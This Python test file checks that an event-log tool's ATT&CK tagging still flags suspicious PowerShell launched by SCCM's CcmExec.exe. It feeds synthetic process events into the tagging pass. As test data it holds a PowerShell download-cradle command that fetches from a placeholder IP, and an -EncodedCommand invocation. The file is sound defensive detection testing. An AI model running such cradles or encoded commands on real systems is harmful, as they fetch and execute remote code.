"""ATT&CK: SCCM's routine PowerShell stays quiet; an encoded or download-cradle one keeps its tag.

Gemini audit 5, GEM5-06 (reproduced by Claude): the benign-pair rule
(CcmExec.exe -> powershell.exe) removed every Execution tag, including the
high-confidence Sigma hits for -EncodedCommand and a download cradle.

Synthetic events through the real tagging pass.
Run: python tests/test_audit5_sccm_suppress.py
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
CHECKS = []
BS = chr(92)
CCM = "C:" + BS + "Windows" + BS + "CCM" + BS + "CcmExec.exe"
PS = "C:" + BS + "Windows" + BS + "System32" + BS + "WindowsPowerShell" + BS + "v1.0" + BS + "powershell.exe"


def check(name, cond, detail=""):
    CHECKS.append((name, bool(cond)))
    print(f"  {'PASS' if cond else 'FAIL'}  {name}" + (f"  -- {detail}" if detail else ""), flush=True)


def p4688(cmd, rid):
    return {"event_id": 4688, "provider": "Microsoft-Windows-Security-Auditing", "channel": "Security",
            "computer": "H", "timestamp": "2024-01-01T10:00:00Z", "record_id": rid, "source_file": "s.evtx",
            "event_data": {"NewProcessName": PS, "ParentProcessName": CCM, "CommandLine": cmd}}


def s1(cmd, rid):
    return {"event_id": 1, "provider": "Microsoft-Windows-Sysmon", "channel": "Microsoft-Windows-Sysmon/Operational",
            "computer": "H", "timestamp": "2024-01-01T10:00:00Z", "record_id": rid, "source_file": "y.evtx",
            "event_data": {"Image": PS, "ParentImage": CCM, "CommandLine": cmd}}


def execution(ev):
    return sorted(t.get("tid") for t in ev.get("attack_tags") or [] if t.get("tactic") == "Execution")


def main() -> int:
    from evtx_tool.analysis.attack_mapping import enrich_and_summarize
    enc = "powershell.exe -NoProfile -EncodedCommand SQBFAFgA"
    cradle = "powershell.exe -c (New-Object Net.WebClient).DownloadString('http://198.51.100.9/a')"
    plain = "powershell.exe -NoProfile -File C:" + BS + "Windows" + BS + "CCM" + BS + "inventory.ps1"
    evs = [p4688(enc, 1), p4688(cradle, 2), p4688(plain, 3), s1(enc, 4), s1(plain, 5)]
    enrich_and_summarize(evs)
    check("4688 SCCM -> PowerShell -EncodedCommand keeps T1059.001", "T1059.001" in execution(evs[0]),
          execution(evs[0]))
    check("4688 SCCM -> PowerShell download cradle keeps T1059.001", "T1059.001" in execution(evs[1]),
          execution(evs[1]))
    check("4688 SCCM -> routine PowerShell script: no Execution tag (control)", execution(evs[2]) == [],
          execution(evs[2]))
    hi = [t for t in evs[3].get("attack_tags") or [] if t.get("tactic") == "Execution"]
    check("Sysmon 1 SCCM -> PowerShell -EncodedCommand keeps its high-confidence T1059.001",
          bool(hi) and all(t.get("attack_confidence") == "high" for t in hi), hi)
    check("Sysmon 1 SCCM -> routine PowerShell script: no Execution tag (control)", execution(evs[4]) == [],
          execution(evs[4]))
    ok = sum(1 for _, c in CHECKS if c)
    print(f"\n{ok}/{len(CHECKS)} checks passed")
    return 0 if ok == len(CHECKS) else 1


if __name__ == "__main__":
    sys.exit(main())
